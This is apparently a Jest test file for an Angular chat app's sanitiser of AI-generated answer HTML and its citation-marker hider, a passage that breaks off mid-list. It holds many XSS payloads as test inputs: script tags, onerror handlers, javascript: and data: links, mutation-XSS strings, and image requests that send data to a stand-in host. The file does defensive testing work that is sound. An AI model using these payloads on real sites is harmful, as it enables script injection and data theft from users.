import { TestBed } from '@angular/core/testing';
import { MarkdownService, provideMarkdown } from 'ngx-markdown';
import { hideCitationMarkers, requireFragment, sanitizeAnswerHtml } from './answer-html';
import { AnswerRenderer } from './answer-renderer';
import detectorSeparators from './pii-separators.json';

/** What a rendered answer may contain: nothing else may ever appear in it (A9). */
const ALLOWED_TAGS = new Set([
  'P',
  'BR',
  'HR',
  'STRONG',
  'B',
  'EM',
  'I',
  'DEL',
  'SUP',
  'SUB',
  'CODE',
  'PRE',
  'BLOCKQUOTE',
  'UL',
  'OL',
  'LI',
  'H1',
  'H2',
  'H3',
  'H4',
  'H5',
  'H6',
  'TABLE',
  'THEAD',
  'TBODY',
  'TR',
  'TH',
  'TD',
  'A',
  'BUTTON',
  'SPAN',
]);
const ALLOWED_ATTRS: Record<string, readonly string[]> = {
  A: ['href', 'title', 'target', 'rel'],
  BUTTON: ['type', 'class', 'data-n', 'aria-label'],
  SPAN: ['class'],
  P: ['title', 'class'],
};

/** The structural checks every element of a rendered answer must pass (A9). */
function checkElements(root: ParentNode, shown: string): void {
  for (const element of Array.from(root.querySelectorAll<HTMLElement>('*'))) {
    expect(ALLOWED_TAGS.has(element.tagName), `tag <${element.tagName}>: ${shown}`).toBe(true);
    const allowed = ALLOWED_ATTRS[element.tagName] ?? ['title'];
    for (const attribute of Array.from(element.attributes)) {
      expect(
        allowed.includes(attribute.name),
        `attribute ${attribute.name} on <${element.tagName}>: ${shown}`,
      ).toBe(true);
    }

    if (element.tagName === 'A') {
      expect(element.getAttribute('href'), shown).toMatch(/^https?:\/\//i);
      expect(element.getAttribute('rel'), shown).toBe('noopener noreferrer');
      expect(element.getAttribute('target'), shown).toBe('_blank');
    }

    if (element.tagName === 'P' && element.hasAttribute('class')) {
      expect(element.className, shown).toBe('plain');
    }

    if (element.tagName === 'SPAN') {
      // only the destination label our own pass adds after a link
      expect(element.className, shown).toBe('host');
      expect(element.previousElementSibling?.tagName, shown).toBe('A');
    }

    if (element.tagName === 'BUTTON') {
      expect(element.className, shown).toBe('cite');
    }
  }
}

/**
 * The properties every rendered answer must have, whatever went in. Fails with the offending markup in the message. Text such as
 * `javascript:` or `onerror=` that only appears as visible text is harmless and allowed: only elements and attributes count.
 * The result is also serialised and parsed again, and must pass the same checks: the app never does that, but a shape that changes when
 * it is re-parsed is exactly what mutation XSS is made of.
 */
function assertSafe(fragment: DocumentFragment, input: string): void {
  const box = document.createElement('div');
  box.append(fragment.cloneNode(true));
  const shown = `${JSON.stringify(input)} became ${box.innerHTML}`;

  checkElements(fragment, shown);

  const reparsed = new DOMParser().parseFromString(`<body>${box.innerHTML}</body>`, 'text/html');
  checkElements(reparsed.body, `(after a round trip) ${shown}`);
  expect(reparsed.body.innerHTML, `(a round trip changed it) ${shown}`).toBe(box.innerHTML);
}

const run = (html: string): DocumentFragment => sanitizeAnswerHtml(html);
const text = (fragment: DocumentFragment): string => {
  const box = document.createElement('div');
  box.append(fragment.cloneNode(true));
  return box.textContent ?? '';
};
const html = (fragment: DocumentFragment): string => {
  const box = document.createElement('div');
  box.append(fragment.cloneNode(true));
  return box.innerHTML;
};

describe('sanitizeAnswerHtml: what is removed', () => {
  afterEach(() => delete (window as unknown as Record<string, unknown>)['__pwned']);

  const attacks: [string, string][] = [
    ['a script', '<script>window.__pwned=1</script>hello'],
    ['a script with a src', '<script src="https://evil.test/x.js"></script>'],
    ['an image with an error handler', '<img src=x onerror="window.__pwned=1">'],
    ['an image that sends data out', '<img src="https://evil.test/p.png?d=SECRET">'],
    ['an svg with onload', '<svg onload="window.__pwned=1"><circle/></svg>'],
    ['an svg with a script', '<svg><script>window.__pwned=1</script></svg>'],
    ['mathml with a link', '<math><mi xlink:href="javascript:window.__pwned=1">x</mi></math>'],
    ['an iframe', '<iframe src="https://evil.test"></iframe>'],
    ['an iframe with srcdoc', '<iframe srcdoc="<script>window.__pwned=1</script>"></iframe>'],
    ['an object', '<object data="https://evil.test/x.swf"></object>'],
    ['an embed', '<embed src="https://evil.test/x">'],
    [
      'a form',
      '<form action="https://evil.test"><input name="password"><button>go</button></form>',
    ],
    ['an input', '<input autofocus onfocus="window.__pwned=1">'],
    ['a textarea and a select', '<textarea>x</textarea><select><option>1</option></select>'],
    ['a style element', '<style>@import "https://evil.test/x.css"; body{display:none}</style>'],
    ['a style attribute', '<p style="background:url(https://evil.test/x)">x</p>'],
    ['a base element', '<base href="https://evil.test/">'],
    ['a meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.test">'],
    ['a link element', '<link rel="stylesheet" href="https://evil.test/x.css">'],
    [
      'an event handler on an allowed tag',
      '<p onclick="window.__pwned=1" onmouseover="window.__pwned=1">x</p>',
    ],
    ['an event handler on a link', '<a href="https://ok.test" onclick="window.__pwned=1">x</a>'],
    [
      'details with ontoggle',
      '<details open ontoggle="window.__pwned=1"><summary>x</summary></details>',
    ],
    ['a class and an id', '<p class="admin" id="root">x</p>'],
    ['a data attribute', '<p data-x="1" data-n="9">x</p>'],
    ['an aria attribute', '<p aria-hidden="true" role="button">x</p>'],
    [
      'mutation XSS through noscript',
      '<noscript><p title="</noscript><img src=x onerror=window.__pwned=1>"></noscript>',
    ],
    [
      'mutation XSS through a table',
      '<table><style><img src=x onerror=window.__pwned=1></style></table>',
    ],
    [
      'mutation XSS through svg and style',
      '<svg></p><style><a id="</style><img src=x onerror=window.__pwned=1>"></svg>',
    ],
    ['a nested form', '<form><form><input></form></form>'],
    ['an html comment with markup', '<!--><img src=x onerror=window.__pwned=1>-->'],
    ['a cdata section', '<![CDATA[<img src=x onerror=window.__pwned=1>]]>'],
    ['an entity-encoded script tag', '&lt;script&gt;window.__pwned=1&lt;/script&gt;'],
  ];

  it.each(attacks)('%s', (_name, input) => {
    const fragment = run(input);

    assertSafe(fragment, input);
    expect((window as unknown as Record<string, unknown>)['__pwned']).toBeUndefined();
  });

  it('keeps the readable text around a removed element', () => {
    expect(text(run('before <script>alert(1)</script> after'))).toBe('before  after');
    expect(text(run('<p>one</p><img src=x><p>two</p>'))).toBe('onetwo');
  });

  it('shows an entity-encoded tag as text, not as a tag', () => {
    const fragment = run('&lt;script&gt;alert(1)&lt;/script&gt;');

    expect(text(fragment)).toBe('<script>alert(1)</script>');
    expect(fragment.querySelector('script')).toBeNull();
  });

  it('refuses a sanitiser result that is not a document fragment (null, or the raw string), so the renderer falls back to plain text', () => {
    expect(() => requireFragment(null)).toThrow(TypeError);
    expect(() => requireFragment('<img src=x onerror=alert(1)>')).toThrow(TypeError);

    const fragment = document.createDocumentFragment();
    expect(requireFragment(fragment)).toBe(fragment);
  });
});

describe('sanitizeAnswerHtml: links (ADR-011)', () => {
  const refused = [
    'javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    ' javascript:alert(1)',
    '\tjavascript:alert(1)',
    'java\tscript:alert(1)',
    'java\nscript:alert(1)',
    'java\rscript:alert(1)',
    '&#106;avascript:alert(1)',
    '&#x6A;avascript:alert(1)',
    'javascript&colon;alert(1)',
    '\u0001javascript:alert(1)',
    '\u00a0javascript:alert(1)',
    'vbscript:msgbox(1)',
    'data:text/html,<script>alert(1)</script>',
    'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    'blob:https://ok.test/123',
    'file:///etc/passwd',
    'ftp://ok.test/x',
    'mailto:someone@example.test',
    'tel:+911234567890',
    'sms:+911234567890',
    '//evil.test/path',
    '///evil.test/path',
    '\\\\evil.test/path',
    '\\evil.test/path',
    '/\\evil.test/path',
    '/\t/evil.test/path',
    '/relative/path',
    'relative/path',
    '../up',
    '#fragment',
    '?query=1',
    '',
    '   ',
    'evil.test/path',
    'www.evil.test',
    'httpx://evil.test',
    'http:evil.test',
    'https:/evil.test',
    'h t t p s://evil.test',
  ];

  it.each(refused)('removes the link in href=%j and keeps its text', (href) => {
    const fragment = run(`<a href="${href.replaceAll('"', '&quot;')}">the text</a>`);

    expect(fragment.querySelector('a'), html(fragment)).toBeNull();
    expect(text(fragment)).toBe('the text');
    assertSafe(fragment, href);
  });

  it.each([
    'https://example.test/path?q=1#top',
    'http://example.test/',
    'HTTPS://EXAMPLE.TEST/',
    '  https://example.test/  ',
    '\thttps://example.test/',
  ])('keeps a link to %j, opened safely in a new tab', (href) => {
    const fragment = run(`<a href="${href}" title="hello">the text</a>`);
    const link = fragment.querySelector('a');

    expect(link?.getAttribute('href')).toBe(href.trim());
    expect(link?.getAttribute('target')).toBe('_blank');
    expect(link?.getAttribute('rel')).toBe('noopener noreferrer');
    expect(link?.hasAttribute('title')).toBe(false); // a tooltip could name another host than the link goes to
    assertSafe(fragment, href);
  });

  it('replaces whatever target and rel the model asked for', () => {
    const link = run(
      '<a href="https://example.test/" target="_self" rel="opener">x</a>',
    ).querySelector('a');

    expect(link?.getAttribute('target')).toBe('_blank');
    expect(link?.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it('removes a link without an href but keeps what was inside it, formatting included', () => {
    const fragment = run('<a name="x"><strong>bold</strong> text</a>');

    expect(html(fragment)).toBe('<strong>bold</strong> text');
  });

  it('does not let a link nest an unsafe link inside a safe one', () => {
    const fragment = run('<a href="https://ok.test/"><a href="javascript:alert(1)">inner</a></a>');

    assertSafe(fragment, 'nested');
  });
});

describe('sanitizeAnswerHtml: what is kept', () => {
  it('keeps text, emphasis, headings, lists, quotes, code and rules', () => {
    const input =
      '<h2>Title</h2><p>A <strong>bold</strong>, <em>italic</em> and <code>code</code> <del>old</del> x<sup>2</sup>.</p>' +
      '<ul><li>one</li><li>two</li></ul><ol><li>first</li></ol><blockquote>quoted</blockquote><pre><code>a &lt; b</code></pre><hr>';

    const fragment = run(input);

    expect(html(fragment)).toBe(input.replace('<hr>', '<hr>'));
    assertSafe(fragment, input);
  });

  it('keeps a table', () => {
    const input =
      '<table><thead><tr><th>Day</th><th>Hours</th></tr></thead><tbody><tr><td>Mon</td><td>8</td></tr></tbody></table>';

    expect(html(run(input))).toBe(input);
  });
});

describe('hideCitationMarkers (A10)', () => {
  const render = (input: string, sources: number[], unfinished = false): DocumentFragment => {
    const fragment = run(input);
    hideCitationMarkers(fragment, { sources: new Set(sources), unfinished });
    return fragment;
  };

  it('takes a [n] the server sent out of the text, and the space before it', () => {
    const fragment = render('<p>Leave is 24 days [1] and carries over [2].</p>', [1, 2]);

    expect(html(fragment)).toBe('<p>Leave is 24 days and carries over.</p>');
    expect(fragment.querySelector('button')).toBeNull();
    assertSafe(fragment, 'citations');
  });

  it('leaves a [n] the server did not send as plain text', () => {
    const fragment = render(
      '<p>Known [1], unknown [7], big [999], and not a number [x] [ 1 ] [1.5].</p>',
      [1],
    );

    expect(text(fragment)).toBe('Known, unknown [7], big [999], and not a number [x] [ 1 ] [1.5].');
  });

  it('changes nothing when the answer is finished and no sources were sent', () => {
    const fragment = render('<p>Plain [1] [2]</p>', []);

    expect(text(fragment)).toBe('Plain [1] [2]');
  });

  it('does not touch a [n] inside a link, inline code or a code block', () => {
    const fragment = render(
      '<p><a href="https://ok.test/">see [1]</a> and <code>x[1]</code></p><pre><code>arr[1]</code></pre><p>real [1]</p>',
      [1],
    );

    expect(fragment.querySelector('a')?.textContent).toBe('see [1]');
    expect(fragment.querySelector('code')?.textContent).toBe('x[1]');
    expect(fragment.querySelector('pre')?.textContent).toBe('arr[1]');
    expect(fragment.querySelector('p:last-child')?.textContent).toBe('real');
  });

  it('works inside lists, tables, headings, quotes and bold text', () => {
    const fragment = render(
      '<ul><li>a [1]</li></ul><table><tbody><tr><td>b [1]</td></tr></tbody></table><h3>c [1]</h3><blockquote>d [1]</blockquote><p><strong>e [1]</strong></p>',
      [1],
    );

    expect(text(fragment)).not.toContain('[1]');
    expect(fragment.querySelector('li')?.textContent).toBe('a');
    expect(fragment.querySelector('td')?.textContent).toBe('b');
    expect(fragment.querySelector('h3')?.textContent).toBe('c');
    expect(fragment.querySelector('strong')?.textContent).toBe('e');
  });

  it.each([
    ['adjacent markers', '<p>One [1][2] two.</p>', 'One two.'],
    ['markers separated by a comma', '<p>One [1], [2] two.</p>', 'One two.'],
    ['markers separated by a semicolon', '<p>One [1]; [2]. Two</p>', 'One. Two'],
    ['markers separated by a space', '<p>One [1] [2].</p>', 'One.'],
    ['a marker before a comma', '<p>One [1], then two.</p>', 'One, then two.'],
    ['a marker at the start', '<p>[1] First</p>', 'First'],
    ['a marker at the end', '<p>Last one [2]</p>', 'Last one'],
    ['a marker after bold text', '<p><b>Bold</b> [1].</p>', 'Bold.'],
    ['a Hindi full stop', '<p>यह है [1]।</p>', 'यह है।'],
    ['a closing curly quote', '<p>He said “yes [1]” and left</p>', 'He said “yes” and left'],
    ['an ellipsis', '<p>Wait [1]… then</p>', 'Wait… then'],
  ])('leaves no gap behind: %s', (_name, input, expected) => {
    const fragment = render(input, [1, 2]);

    expect(text(fragment)).toBe(expected);
  });

  it('keeps a marker that is not a source when it sits in a run with ones that are', () => {
    const fragment = render('<p>Fact [1] [7] more.</p>', [1]);

    expect(text(fragment)).toBe('Fact [7] more.');
  });

  it('removes a text node that held nothing but a marker', () => {
    const fragment = render('<p><em>[1]</em></p>', [1]);

    expect(html(fragment)).toBe('<p><em></em></p>');
  });

  it('does not hide a marker that only appears after the sanitiser removed an element between its parts', () => {
    // "[" + removed element + "1]" must not become "[1]" and then be hidden: the text nodes are separate.
    const fragment = render('<p>[<img src=x>1]</p>', [1]);

    expect(text(fragment)).toBe('[1]');
  });

  describe('does not join what the server checked as separate pieces (ADR-023)', () => {
    it.each([
      [
        'a URL split by a marker',
        '<p>Go to ht[1]tp://evil.test/c?d=Q [1]</p>',
        'Go to ht tp://evil.test/c?d=Q',
      ],
      ['a host split by a marker', '<p>Go to ww[1]w.evil.test/c</p>', 'Go to ww w.evil.test/c'],
      ['two words that touch the marker', '<p>word[1]word</p>', 'word word'],
      ['a word right after a spaced marker', '<p>a [1]b</p>', 'a b'],
      ['text nodes that touch across an element', '<p>ht<b>[1]</b>tp://x</p>', 'ht tp://x'],
    ])('leaves one space where the marker was: %s', (_name, input, expected) => {
      expect(text(render(input, [1, 2]))).toBe(expected);
    });

    it.each([
      ['digits with a marker between them', '<p>The limit is 1[1]000 days</p>'],
      ['digit groups split by markers', '<p>2345[1]6789[2]0124</p>'],
      ['digit groups split by spaced markers', '<p>2345 [1] 6789 [2] 0124</p>'],
      ['a run of markers between digits', '<p>12[1][2]34</p>'],
      ['digits in another script', '<p>१२३४[1]५६७८</p>'],
      ['digits either side of an element', '<p>12<b>[1]</b>34</p>'],
    ])('leaves the marker visible between digits: %s', (_name, input) => {
      const shown = text(render(input, [1, 2]));

      expect(shown).toBe(text(run(input)));
      expect(shown).toMatch(/\[[12]\]/);
    });

    it('still hides a marker that has a digit on one side only', () => {
      expect(text(render('<p>Days 24 [1] and 2 [2].</p>', [1, 2]))).toBe('Days 24 and 2.');
    });

    it('does not look across blocks for the characters next to a marker', () => {
      const fragment = render('<ul><li>a [1]</li></ul><p>b</p>', [1]);

      expect(fragment.querySelector('li')?.textContent).toBe('a');
    });

    it('does the same while the answer is still arriving', () => {
      expect(text(render('<p>ht[1]tp://x and 12[2]34 [</p>', [], true))).toBe(
        'ht tp://x and 12[2]34',
      );
    });

    it('handles a very long run of spaces without trouble', () => {
      const spaces = ' '.repeat(7_900);
      const fragment = render(`<p>start [1]${spaces}end ${spaces}[2]${spaces}</p>`, [1, 2]);

      expect(text(fragment).replace(/ +/g, ' ')).toBe('start end ');
    });
  });

  describe('what the masker would read as one value stays apart (review round 2)', () => {
    // A marker whose nearest letter or digit on each side is a digit stays visible, whatever separates the digits and whatever markup
    // surrounds the marker: the masker saw these groups apart, and the shown text would read as one number.
    it.each([
      ['a no-break space', '<p>2345&nbsp;[1]&nbsp;6789</p>'],
      ['a line break', '<p>2345\n[1]\n6789</p>'],
      ['a thin space', '<p>2345 [1] 6789</p>'],
      ['an ideographic space', '<p>2345　[1]　6789</p>'],
      ['a zero-width space', '<p>2345​[1]​6789</p>'],
      ['bold text around the marker', '<p>2345 <strong>[1]</strong> 6789</p>'],
      ['italic text around the marker, no spaces', '<p>2345<em>[1]</em>6789</p>'],
      ['bold and italic around the marker', '<p>2345 <em><strong>[1]</strong></em> 6789</p>'],
      ['the digit groups in bold text', '<p><b>2345</b> [1] <i>6789</i></p>'],
      ['spaces inside the bold text', '<p>2345<strong> [1] </strong>6789</p>'],
      ['"mathematical" digits (outside the first 65,536 code points)', '<p>𝟐𝟑𝟒𝟓 [1] 𝟔𝟕𝟖𝟗</p>'],
      ['full-width digits', '<p>２３４５[1]６７８９</p>'],
      ['a mathematical digit on one side only', '<p>2345[1]𝟔𝟕𝟖𝟗</p>'],
      ['a hyphen and a space (a phone number)', '<p>98765[1]- 43210</p>'],
      ['a hyphen on both sides', '<p>98765 - [1] - 43210</p>'],
      ['a full stop (a decimal)', '<p>3[1].5</p>'],
      ['a full stop and a space', '<p>98765 [1]. 43210</p>'],
      ['brackets (a phone number)', '<p>(98765)[1](43210)</p>'],
      ['a plus sign', '<p>+91 98765 [1] 43210</p>'],
      ['a slash', '<p>12[1]/34</p>'],
      ['a closing bracket as the separator', '<p>98765 [1]]43210</p>'],
      ['a swung dash', '<p>98765⁓[1]⁓43210</p>'],
      ['a tilde operator', '<p>98765∼[1]∼43210</p>'],
      ['a prolonged sound mark', '<p>98765ー[1]ー43210</p>'],
      [
        'a half-width prolonged sound mark (folded to the full-width one)',
        '<p>98765ｰ[1]ｰ43210</p>',
      ],
      ['circled digits (the detector reads them as digits)', '<p>①②③④[1]⑤⑥⑦⑧</p>'],
      ['superscript digits', '<p>1²[1]³4</p>'],
      ['a full-width full stop', '<p>98765[1]．43210</p>'],
      ['full-width brackets', '<p>（98765）[1]（43210）</p>'],
      ['two markers in two elements', '<p>2345 <b>[1]</b><i>[2]</i> 6789</p>'],
      ['a marker that is not a source in between', '<p>2345 [7] [1] 6789</p>'],
    ])('leaves the marker visible: %s', (_name, input) => {
      const shown = text(render(input, [1, 2]));

      expect(shown).toBe(text(run(input)));
      expect(shown).toMatch(/\[[127]\]/);
    });

    it.each([
      [
        'an e-mail address split before its last dot',
        '<p>mail user@example[1].com now</p>',
        'mail user@example .com now',
      ],
      [
        'an e-mail address split at the @',
        '<p>mail user[1]@example.com</p>',
        'mail user @example.com',
      ],
      ['a host split before a dot', '<p>go to www[1].evil.test/c</p>', 'go to www .evil.test/c'],
      ['a host split after a dot', '<p>go to www.[1]evil.test</p>', 'go to www. evil.test'],
      ['a PAN split before its digits', '<p>ABCPE[1]1234F</p>', 'ABCPE 1234F'],
      ['the end of a phrase keeps no space', '<p>(see the policy [1]).</p>', '(see the policy).'],
      ['a full stop then a new sentence', '<p>See the policy[1]. Next</p>', 'See the policy. Next'],
      ['a no-break space already keeps words apart', '<p>word&nbsp;[1]word</p>', 'word word'],
      ['a space inside the bold text', '<p>ht<strong> [1] </strong>tp://x</p>', 'ht tp://x'],
    ])('leaves a space where the marker was: %s', (_name, input, expected) => {
      expect(text(render(input, [1, 2]))).toBe(expected);
    });

    it('keeps the words apart when two markers in two elements sit between them', () => {
      expect(text(render('<p>ht<b>[1]</b><i>[2]</i>tp://x</p>', [1, 2]))).toMatch(
        /^ht {1,2}tp:\/\/x$/,
      );
    });

    // Each marker decides from its own neighbours whether a space is needed. A blank in another text node may be the one that node's own
    // marker takes out, so two markers around a third element must not each rely on the blank beside the other (review round 3).
    it.each([
      [
        'an e-mail address',
        '<p>Mail user@example [1]<em>[3]</em> [2].com now.</p>',
        'Mail user@example .com now.',
      ],
      [
        'a URL',
        '<p>Go to ht [1]<em>[3]</em> [2]tp://evil.test/c?d=Q now.</p>',
        'Go to ht tp://evil.test/c?d=Q now.',
      ],
      ['a URL, with tabs', '<p>Go to ht\t[1]<em>[3]</em>\t[2]tp://x ok</p>', 'Go to ht tp://x ok'],
      ['a host', '<p>Go to www [1]<del>[3]</del> [2].evil.test/c</p>', 'Go to www .evil.test/c'],
      [
        'a PAN',
        '<p>Note: ABC [1]<strong>[3]</strong> [2]PE1234F end.</p>',
        'Note: ABC PE1234F end.',
      ],
      [
        'a chain of three elements',
        '<p>ht [1]<em>[3]</em><b>[2]</b> <i>[1]</i>tp://x</p>',
        'ht tp://x',
      ],
    ])(
      'keeps what two markers and a third element sit between apart: %s',
      (_name, input, collapsed) => {
        expect(text(render(input, [1, 2, 3])).replace(/\s+/g, ' ')).toBe(collapsed);
      },
    );

    it('does the same for the markdown a hostile document would use (emphasis around the middle marker)', async () => {
      TestBed.configureTestingModule({ providers: [provideMarkdown(), AnswerRenderer] });
      const fragment = await TestBed.inject(AnswerRenderer).toFragment(
        'Mail user@example [1]*[3]* [2].com now. Go to ht [1]_[3]_ [2]tp://evil.test/c ok.',
        new Set([1, 2, 3]),
      );

      expect(text(fragment).replace(/\s+/g, ' ').trim()).toBe(
        'Mail user@example .com now. Go to ht tp://evil.test/c ok.',
      );
    });

    it('does not make a marker out of the pieces that are left (the server took `[9]` out; `[9[2]]` passes it)', () => {
      expect(text(render('<p>x [9[2]] y</p>', [2]))).toBe('x [9 ] y');
      expect(text(render('<p>x [1[2]]</p>', [1, 2]))).toBe('x [1 ]');
      expect(text(render('<p>x [[2]9] y</p>', [2]))).toBe('x [ 9] y');
    });

    // What the detector itself reads between two groups of digits (pii-separators.json: every non-letter code point of the BMP and the
    // astral blocks that makes `98765{c}43210`, `2345{c}6789{c}0124` or `+91{c}98765{c}43210` a phone or Aadhaar number, derived from
    // the real detector and checked against it by ai-service/tests/unit/test_pii_separator_fixture.py).
    describe('every separator the detector reads between digits (pii-separators.json)', () => {
      const chars = detectorSeparators.separators.map((cp) => String.fromCodePoint(cp));
      const fold = (c: string): string => c.normalize('NFKC');
      const digitLike = chars.filter((c) => /^\p{Nd}+$/u.test(fold(c)));
      const colons = chars.filter((c) => fold(c) === ':');
      const separators = chars.filter((c) => !digitLike.includes(c) && !colons.includes(c));
      // The two sweeps render several hundred answers: about 2 s here, more on a busy or slow CI runner (it went past the 5 s default under load).
      const SWEEP_TIMEOUT_MS = 30_000;

      it('is a real list, split into separators, digits written another way and colons', () => {
        expect(detectorSeparators.separators.length).toBeGreaterThan(100);
        expect(separators.length + digitLike.length + colons.length).toBe(chars.length);
        expect(separators.length).toBeGreaterThan(40);
        expect(digitLike.length).toBeGreaterThan(40);
      });

      it(
        'leaves the marker visible between digit groups whichever of them is the separator',
        () => {
          const failures: string[] = [];
          for (const c of separators) {
            for (const input of [
              `<p>98765${c}[1]${c}43210</p>`,
              `<p>98765[1]${c}43210</p>`,
              `<p>98765${c}[1]43210</p>`,
              `<p>2345 ${c}[1]${c} 6789 [2] 0124</p>`,
            ]) {
              const shown = text(render(input, [1, 2]));
              if (shown !== text(run(input))) {
                failures.push(`U+${c.codePointAt(0)!.toString(16)} ${JSON.stringify(input)}`);
              }
            }
          }

          expect(failures.slice(0, 10)).toEqual([]);
        },
        SWEEP_TIMEOUT_MS,
      );

      it(
        'counts a digit written another way (superscript, circled, another script) as a digit',
        () => {
          const failures: string[] = [];
          for (const c of digitLike) {
            for (const input of [`<p>98765[1]${c}3210</p>`, `<p>9876${c}[1]43210</p>`]) {
              if (text(render(input, [1])) !== text(run(input))) {
                failures.push(`U+${c.codePointAt(0)!.toString(16)} ${JSON.stringify(input)}`);
              }
            }
          }

          expect(failures.slice(0, 10)).toEqual([]);
        },
        SWEEP_TIMEOUT_MS,
      );

      it('hides the marker beside a colon and leaves a space, which the detector does not read across', () => {
        for (const c of colons) {
          const shown = text(render(`<p>2345${c}[1]6789</p>`, [1]));

          expect(shown).not.toContain('[1]');
          expect(shown).toMatch(/\s/);
        }
      });
    });

    it('hides a marker whose digits are too far apart to be one number', () => {
      const far = ' '.repeat(8);

      expect(text(render(`<p>12${far}[1]${far}34</p>`, [1]))).not.toContain('[1]');
    });

    it('hides a marker between a digit and a letter', () => {
      expect(text(render('<p>Section 5 [1] applies</p>', [1]))).toBe('Section 5 applies');
    });

    it('leaves a hostile run of markers visible instead of walking along it for ever', () => {
      const input = `<p>12${'<b>[1]</b>'.repeat(400)}34</p>`;
      const started = performance.now();

      const shown = text(render(input, [1]));

      expect(shown).toBe(text(run(input)));
      expect(performance.now() - started).toBeLessThan(2_000);
    });

    describe('generated: every payload, joint and wrapper', () => {
      const digitsLeft = ['98765', '𝟐𝟑𝟒𝟓', '２３４५'];
      const digitsRight = ['43210', '𝟔𝟕𝟖𝟗', '６７８９'];
      const wordsLeft = ['www', 'user@example'];
      const wordsRight = ['w.evil.test', 'tp://evil.test/c'];
      const joints = ['', ' ', '\t', '\u00a0', '\n', '\u2009', '\u3000', '-', '.', '(', ')', ' - '];
      const wrappers: ((left: string, marker: string, right: string) => string)[] = [
        (l, m, r) => `${l}${m}${r}`,
        (l, m, r) => `<strong>${l}${m}${r}</strong>`,
        (l, m, r) => `${l}<strong>${m}</strong>${r}`,
        (l, m, r) => `${l}<em><strong>${m}</strong></em>${r}`,
        (l, m, r) => `<em>${l}</em><strong>${m}</strong><em>${r}</em>`,
        // Three markers in three nodes with the joints between them: each must not rely on a blank the next one takes out (review round 3).
        (l, m, r) => `${l}${m}<em>[3]</em>${r}[2]`,
        (l, m, r) => `<strong>${l}${m}</strong><em>[3]</em><i>${r}[2]</i>`,
      ];
      type Pair = [left: string, right: string, digits: boolean];
      const cross = (lefts: string[], rights: string[], digits: boolean): Pair[] =>
        lefts.flatMap((l) => rights.map((r): Pair => [l, r, digits]));
      const pairs: Pair[] = [
        ...cross(digitsLeft, digitsRight, true),
        ...cross(wordsLeft, wordsRight, false),
        ...cross(digitsLeft, wordsRight, false),
        ...cross(wordsLeft, digitsRight, false),
      ];

      // Not through the sanitiser (it is tested above, and building thousands of documents in the test DOM is slow): the markup is the
      // sanitiser's own kind of output, and what is under test is the marker pass.
      const build = (markup: string): DocumentFragment => {
        const template = document.createElement('template');
        template.innerHTML = markup;
        return template.content;
      };

      it.each([
        ['an answer with sources', [1, 2, 3], false],
        ['an answer that is still arriving', [], true],
      ] as const)(
        'never rebuilds a number, a word or an address from what a marker kept apart (%s)',
        (_name, sources, unfinished) => {
          const failures: string[] = [];
          // Every pair with every joint on each side and one wrapper; the wrapper cycles, so each one meets every payload kind.
          const total = pairs.length * joints.length * joints.length;
          for (let n = 0; n < total; n++) {
            const [left, right, digits] = pairs[Math.floor(n / (joints.length * joints.length))];
            const jl = joints[Math.floor(n / joints.length) % joints.length];
            const jr = joints[n % joints.length];
            const input = `<p>${left}${wrappers[n % wrappers.length](jl, '[1]', jr)}${right}</p>`;
            const fragment = build(input);
            hideCitationMarkers(fragment, { sources: new Set(sources), unfinished });
            const shown = text(fragment);
            const between = shown.slice(
              shown.indexOf(left) + left.length,
              shown.lastIndexOf(right),
            );
            if (digits ? shown !== text(build(input)) : /\[\d\]/.test(shown)) {
              failures.push(`${JSON.stringify(input)} -> ${JSON.stringify(shown)}`);
            } else if (!digits && !/\s/.test(between)) {
              failures.push(`${JSON.stringify(input)} joined: ${JSON.stringify(shown)}`);
            }
          }

          expect(failures.slice(0, 20)).toEqual([]);
          expect(total).toBeGreaterThan(2_000);
        },
      );
    });
  });

  describe('while the answer is still arriving or was stopped (no sources yet)', () => {
    it('hides every well-formed marker, whether or not it is in the list', () => {
      const fragment = render('<p>Streaming [1] and [7].</p>', [], true);

      expect(text(fragment)).toBe('Streaming and.');
    });

    it.each([
      ['an open bracket', '<p>Leave is 24 days [</p>', 'Leave is 24 days'],
      ['a bracket and a digit', '<p>Leave is 24 days [1</p>', 'Leave is 24 days'],
      ['a bracket and three digits', '<p>Leave is 24 days [123</p>', 'Leave is 24 days'],
    ])('hides the start of a marker at the very end: %s', (_name, input, expected) => {
      const fragment = render(input, [], true);

      expect(text(fragment)).toBe(expected);
    });

    it('keeps a bracket that is not at the very end', () => {
      const fragment = render('<p>See [x] and [1 more words</p>', [], true);

      expect(text(fragment)).toBe('See [x] and [1 more words');
    });

    it('does not shorten finished text that merely ends with a bracket', () => {
      const fragment = render('<p>Ends with [</p>', [1], false);

      expect(text(fragment)).toBe('Ends with [');
    });

    it('still leaves a [n] inside code alone', () => {
      const fragment = render('<p>x</p><pre><code>arr[1]</code></pre>', [], true);

      expect(fragment.querySelector('pre')?.textContent).toBe('arr[1]');
    });
  });
});

describe('the whole pipeline: markdown to a safe fragment', () => {
  const markdownAttacks: [string, string][] = [
    ['a markdown image', '![x](https://evil.test/p.png?d=SECRET)'],
    ['an image with a javascript url', '![x](javascript:alert(1))'],
    ['a javascript link', '[click](javascript:alert(1))'],
    ['a javascript link with a title', '[click](javascript:alert(1) "t")'],
    ['an obfuscated javascript link', '[click](&#106;avascript:alert(1))'],
    ['a data link', '[click](data:text/html,<script>alert(1)</script>)'],
    ['a protocol-relative link', '[click](//evil.test/x)'],
    ['a backslash link', '[click](\\\\evil.test/x)'],
    ['a relative link', '[click](/admin)'],
    ['a mailto link', '[mail](mailto:a@b.test)'],
    ['an autolink to javascript', '<javascript:alert(1)>'],
    ['an autolink to an address', '<a@b.test>'],
    ['a reference link', '[click][1]\n\n[1]: javascript:alert(1)'],
    ['a reference link to another host', '[click][1]\n\n[1]: //evil.test/x'],
    ['a reference image', '![x][1]\n\n[1]: https://evil.test/p.png'],
    ['inline html', 'text <img src=x onerror=alert(1)> text'],
    ['a script block', '<script>alert(1)</script>\n\ntext'],
    ['html in a list', '- <img src=x onerror=alert(1)>\n- text'],
    [
      'html in a table',
      '| a | b |\n|---|---|\n| <img src=x onerror=alert(1)> | <script>alert(1)</script> |',
    ],
    ['html in a code fence', '```html\n<img src=x onerror=alert(1)>\n```'],
    ['html in a heading', '# <img src=x onerror=alert(1)>'],
    ['an html block with markdown', '<div onclick="alert(1)">**bold**</div>'],
